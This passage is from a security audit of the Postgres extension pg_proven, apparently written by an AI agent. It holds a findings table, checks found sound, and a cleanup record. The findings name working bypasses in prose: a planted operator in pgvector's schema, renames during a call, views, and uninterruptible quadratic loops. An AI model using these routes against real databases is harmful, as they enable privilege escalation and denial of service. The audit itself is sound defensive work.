| T10 | Stack: yes | AND and AND NOT are flat. Memory and CPU: V6, V7, V8. |
| T11 | Half | MAX_PAUSED bounds the processes (U8 fixed). V13 starvation; the 64 shared slots unchanged; U7 documented. |
| T12 | Yes | verify and measure_recall refuse row security for non-owners. calibrate does not (V14). |
| T13 | Yes | search_path pinned; SQL-standard bodies for the two constructors. |
| T14 | Yes (code) | SELECT checked before `index_open`. |
| T17 / U2 | Yes against an operator planted in pgvector's schema | measure_recall, calibrate and verify on `d.items_idx` with `public.<->(d.emb4, vector)` planted: nothing ran. A rename during the call gets around it (V2b). |
| U1 | Yes | See T1 drain. |
| U3 | Yes | Refused with an ERROR instead of running owner code in the reader's session. |
| U4 | Yes | Every comparison in the 0.1.0 to 0.2.0 DO blocks is oid = oid, name = unknown or text = text, each with an exact pg_catalog match found first. pg-T23 no longer ships the 0.1.0 or 0.2.0 install scripts. |
| U5 | Before a call: yes. Otherwise: no | `public_old.proven_verify` after a rename was refused. V1 (DECLARE before the check) and V2 (rename during a call) get around it; V3 is the same weakness for pgvector's schema. |
| U6 | For casts on a table's columns: yes | A view (V5) and a rename of pgvector's schema (V3) get around it. |
| U7, U9, U11 | Unchanged, documented | Fold workers are in the same class (V9) and not documented. |
| U8 | Yes | At most two paused processes. |
| U10 | Partly | Term sets are borrowed and budgeted; AND NOT is flat. Intermediate sets (V6), tokens before the cap (V7), and quadratic, uninterruptible loops (V8) remain. |
| U12 | Partly | The old install scripts are gone from pg-T23; 0.1.0 to 0.3.0 is documented as broken. |
| U13 | Comment fixed. The double read is harmless | Within a scan, the index stays open. Postgres 18 reloads an open index's relcache entry with `RelationReloadIndexInfo`, which keeps `rd_indexprs` and `rd_indpred`. So `trusted_code` and the evaluation read copies of the same trees. |
| N1 | pg_proven adds no new identity | `trusted_code` reads the trees the planner already built in the backend. In a parallel worker it may build them, as the same user. N2 is a second core path. |

## Checked and found sound

- **The allow-list (`untrusted_function`), node by node:**
  - FuncExpr, OpExpr, DistinctExpr, NullIfExpr and ScalarArrayOpExpr: function owners are checked through `check_functions_in_node`. A hashed SAOP's `hashfuncid` is set only by the planner's `convert_saop_to_hashed_saop`, never by `expression_planner`.
  - CoerceViaIO: both I/O functions are checked.
  - ArrayCoerceExpr: `elemexpr` is walked.
  - CoerceToDomain: the domain chain is checked.
  - Every typed node's result type must belong to a superuser. That refuses another role's enum, composite, range or domain, and a table's row type (whole-row Var), anywhere in the tree, Consts included.
  - The walk covers the trees as `RelationGetIndex*` returns them: SQL functions inlined, negators substituted. Those are the trees that are evaluated, so an inlined body or a negator of another role's is visible to the walk.
  - Another role's operator estimators need functions with `internal` arguments, which only C can provide.
  - CREATE INDEX's immutability check keeps out `pg_input_is_valid`, `jsonb_populate_record`, `to_json`, `format` and the reg* input functions.
  - Collations of another role run no code.
- **Where index code is evaluated in a query's backend:** only `each_table_row` (checked) and the drain's `pass` (checked at rescan). `ambuild` runs under Postgres's own owner switch. The rebuild worker evaluates only inside `OwnerContext`; it opens the table and index before switching, but builds no expression tree until after. `policy.rs` reads `indkey` only. `aminsert`, folds and VACUUM read vectors and pages.
- **Whose rights:**
  - SECURITY DEFINER functions, views, security_invoker views and row security policies: `GetUserId()` is the querier, or a definer whose own code already runs.
  - A cursor returned by another role's SECURITY DEFINER function can already run that role's code as the fetcher in core Postgres.
  - Partitions and inheritance children of another owner need the parent owner's (or a superuser's) act. The test uses the scanned relation's owner, as Postgres's REINDEX of a partition does.
- **The new ERROR:** it fires only on queries of the index owner's own table, which that owner could close to others anyway. It is not worse than before, apart from V11, and apart from plans saved before a cache was lost under U9.
- **Reindex worker:** reads pg_proven's schema name each time, `quote_ident`, exact casts, SRO and read-only.
- **The vquery token cap, depth limit and flat AND NOT:** they work. `distinct` is bounded by the cap.
- **Install and update scripts:** every runtime name in PL/pgSQL bodies is pinned to `pg_catalog, pg_temp`, or is `@extschema@`/`@extschema:vector@`. The leftovers are V1 and V3 (resolved at run time) and the dynamic SQL in V2. Every SQL and PL/pgSQL function of 0.2.0 is replaced by the update.
- **Superuser-owned IMMUTABLE SQL or PL/pgSQL functions in the cluster:** all have SQL-standard bodies, except the set-returning `information_schema._pg_expandarray`.

## Cleanup

The cluster was stopped with `pg_ctl -m fast`, and `/dev/shm/audit3` and `/root/vecbench/pg-audit3` were removed. pg-T23 was not changed (md5 04d41be7). No other cluster, port, process or directory was touched. Nothing was built, and no network was used. The only processes ended were my own: one victim query I cancelled, and one backend of v that I terminated for V8.
